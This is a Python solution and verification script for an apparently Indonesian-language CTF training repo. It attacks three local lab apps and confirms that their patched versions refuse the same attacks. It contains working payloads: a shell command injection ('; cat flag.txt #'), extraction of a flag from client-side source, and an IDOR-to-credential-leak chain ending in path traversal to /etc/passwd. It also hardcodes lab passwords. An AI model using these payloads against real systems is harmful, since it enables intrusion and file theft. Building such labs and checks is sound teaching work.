#!/usr/bin/env python3
"""Verifikasi semua lab cyber-ctf.

Menyerang lab versi vulnerable (harus berhasil),
lalu menyerang versi patched (harus ditolak).

Jalankan lab dulu, lalu:
    python3 solution/solve_all.py

Tanpa argumen = cek semua. Atau: python3 solution/solve_all.py 1 3
"""
import json
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

VULN = {1: "http://127.0.0.1:8001", 2: "http://127.0.0.1:8002", 3: "http://127.0.0.1:8003"}
PATCHED = {1: "http://127.0.0.1:8011", 2: "http://127.0.0.1:8002", 3: "http://127.0.0.1:8013"}

GREEN, RED, DIM, RESET = "\033[32m", "\033[31m", "\033[2m", "\033[0m"
results = []


def check(name, ok, detail=""):
    results.append((name, ok))
    mark = f"{GREEN}PASS{RESET}" if ok else f"{RED}FAIL{RESET}"
    print(f"  [{mark}] {name}" + (f" {DIM}{detail}{RESET}" if detail else ""))


def req(url, data=None, cookie=None, timeout=8):
    body = urllib.parse.urlencode(data).encode() if data else None
    r = urllib.request.Request(url, data=body)
    if cookie:
        r.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), e.headers
    except Exception as e:
        return 0, str(e), {}


def get_cookie(headers, *names):
    """Ambil cookie pertama yang cocok dari daftar nama (lab2='sid', lab3='session')."""
    raw = headers.get("Set-Cookie", "") or ""
    names = names or ("session", "sid")
    for part in raw.split(";"):
        k, _, v = part.strip().partition("=")
        if k in names and v:
            return f"{k}={v}"
    return None


def alive(url):
    code, _, _ = req(url, timeout=3)
    return code != 0


# ---------------------------------------------------------------- LAB 1
def lab1():
    print("\nLAB 1 — Command Injection")
    if not alive(VULN[1]):
        print(f"  {DIM}skip: {VULN[1]} tidak jalan{RESET}")
        return
    payload = "hello; cat flag.txt #"
    code, body, _ = req(VULN[1] + "/index.php", {"inputText": payload})
    check("vulnerable: exploit berhasil ambil flag", "FLAG{" in body,
          body[body.find("FLAG{") : body.find("FLAG{") + 30] if "FLAG{" in body else "no flag")

    code, body, _ = req(PATCHED[1] + "/index.php", {"inputText": payload})
    leaked = "FLAG{" in body or "uid=" in body
    check("patched: exploit ditolak", not leaked, f"HTTP {code}")
    check("patched: hash tetap dihitung", len(body) > 0 and code == 200)


# ---------------------------------------------------------------- LAB 2
def lab2():
    print("\nLAB 2 — Client-side Auth Bypass")
    import pathlib

    p = pathlib.Path(__file__).resolve().parent.parent / "labs/02-client-auth-bypass/vulnerable/index.html"
    if p.exists():
        src = p.read_text()
        check("vulnerable: kredensial ada di source", "CREDS" in src)
        check("vulnerable: flag ada di source", "FLAG_CODES" in src)
        codes = src.split("FLAG_CODES = '")[1].split("'")[0]
        flag = "".join(chr(int(n)) for n in codes.split(","))
        check("vulnerable: flag bisa di-decode offline", flag.startswith("FLAG{"), flag)

    if not alive(PATCHED[2]):
        print(f"  {DIM}skip: {VULN[2]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[2] + "/login", {"user": "admin", "pass": "7f3a9c2e1b5d8f4a"})
    ck = get_cookie(hdrs)
    check("patched: login benar -> 303", code == 303, f"HTTP {code}")
    code, body, _ = req(PATCHED[2] + "/dashboard", cookie=ck)
    check("patched: flag hanya setelah login", "FLAG{" in body)
    code, body, _ = req(PATCHED[2] + "/dashboard")
    check("patched: tanpa sesi -> 403", code == 403, f"HTTP {code}")
    code, _, _ = req(PATCHED[2] + "/login", {"user": "admin", "pass": "salah"})
    check("patched: password salah -> 401", code == 401, f"HTTP {code}")


# ---------------------------------------------------------------- LAB 3
def lab3():
    print("\nLAB 3 — IDOR -> Cred Leak -> Path Traversal")
    if not alive(VULN[3]):
        print(f"  {DIM}skip: {VULN[3]} tidak jalan{RESET}")
        return

    # --- vulnerable ---
    code, _, hdrs = req(VULN[3] + "/login", {"username": "guest", "password": "guest2026"})
    ck = get_cookie(hdrs)
    check("vulnerable: login guest", code == 303 and ck is not None, f"HTTP {code}")

    code, body, _ = req(VULN[3] + "/api/ticket/1", cookie=ck)
    check("vulnerable: IDOR baca tiket user lain", code == 200 and "owner_id" in body)

    # cari tiket yang berisi kredensial
    cred = None
    for i in range(0, 12):
        c, b, _ = req(f"{VULN[3]}/api/ticket/{i}", cookie=ck)
        if c == 200 and "admin / " in b:
            cred = b.split("admin / ")[1].split(".")[0].split()[0].strip()
            break
    check("vulnerable: kredensial admin bocor di tiket", cred is not None, cred or "-")

    if cred:
        code, _, hdrs = req(VULN[3] + "/login", {"username": "admin", "password": cred})
        admin_ck = get_cookie(hdrs)
        check("vulnerable: login sebagai admin", code == 303, f"HTTP {code}")
        code, body, _ = req(VULN[3] + "/admin/", cookie=admin_ck)
        check("vulnerable: panel admin terbuka", code == 200 and "log_viewer" in body)
        trav = "/admin/logs?file=" + urllib.parse.quote("../../../../../../etc/passwd", safe="")
        code, body, _ = req(VULN[3] + trav, cookie=admin_ck)
        check("vulnerable: path traversal berhasil", code == 200 and "root:x:0:0" in body, f"HTTP {code}")

    # --- patched ---
    if not alive(PATCHED[3]):
        print(f"  {DIM}skip: {PATCHED[3]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "guest", "password": "guest2026"})
    pck = get_cookie(hdrs)
    code, body, _ = req(PATCHED[3] + "/api/ticket/1", cookie=pck)
    check("patched: IDOR diblok", code == 403, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/ticket/3", cookie=pck)
    check("patched: tiket sendiri tetap boleh", code == 200, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/users", cookie=pck)
    check("patched: daftar user diblok untuk non-admin", code == 403, f"HTTP {code}")

    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "admin", "password": "Cl3arD3sk_Adm1n_2026"})
    ack = get_cookie(hdrs)
    trav = "/admin/logs?file=" + urllib.parse.quote("../../../../../../etc/passwd", safe="")
    code, body, _ = req(PATCHED[3] + trav, cookie=ack)
    check("patched: traversal diblok", code == 400, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/admin/logs?file=app.log", cookie=ack)
    check("patched: log normal tetap jalan", code == 200, f"HTTP {code}")


def main():
    which = [int(a) for a in sys.argv[1:]] or [1, 2, 3]
    print("Verifikasi lab cyber-ctf" + "\n" + "=" * 52)
    t0 = time.time()
    for n in which:
        {1: lab1, 2: lab2, 3: lab3}[n]()
    ok = sum(1 for _, o in results if o)
    tot = len(results)
    print("\n" + "=" * 52)
    print(f"{ok}/{tot} cek lolos  ({time.time() - t0:.1f}s)")
    return 0 if ok == tot else 1


if __name__ == "__main__":
    sys.exit(main())
